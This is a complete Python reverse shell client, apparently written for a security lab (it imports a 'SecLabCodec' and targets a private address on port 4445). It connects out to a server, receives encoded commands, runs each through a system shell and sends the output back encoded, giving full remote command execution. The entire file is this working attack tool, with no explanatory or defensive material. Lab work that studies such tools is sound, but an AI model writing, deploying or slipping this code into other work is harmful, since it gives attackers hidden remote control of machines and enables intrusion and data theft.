from __future__ import annotations

import socket
import struct
import subprocess
from seclab_codec import SecLabCodec

SERVER_IP = "10.10.50.10"
SERVER_PORT = 4445


def recv_exact(sock: socket.socket, n: int) -> bytes | None:
    buf = bytearray()
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            return None
        buf.extend(chunk)
    return bytes(buf)


def send_msg(sock: socket.socket, payload: bytes) -> None:
    header = struct.pack("!I", len(payload))
    sock.sendall(header + payload)


def recv_msg(sock: socket.socket) -> bytes | None:
    header = recv_exact(sock, 4)
    if header is None:
        return None
    (msg_len,) = struct.unpack("!I", header)
    return recv_exact(sock, msg_len)


def main() -> None:
    codec = SecLabCodec(channel="TCP")
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((SERVER_IP, SERVER_PORT))
    try:
        while True:
            raw_cmd = recv_msg(s)
            if raw_cmd is None:
                break
            cmd = codec.decode(raw_cmd).decode("utf-8", errors="replace").strip()
            if cmd.lower() == "exit":
                break
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            output = result.stdout + result.stderr
            if not output:
                output = "[no output]\n"
            send_msg(s, codec.encode(output))
    finally:
        s.close()


if __name__ == "__main__":
    main()
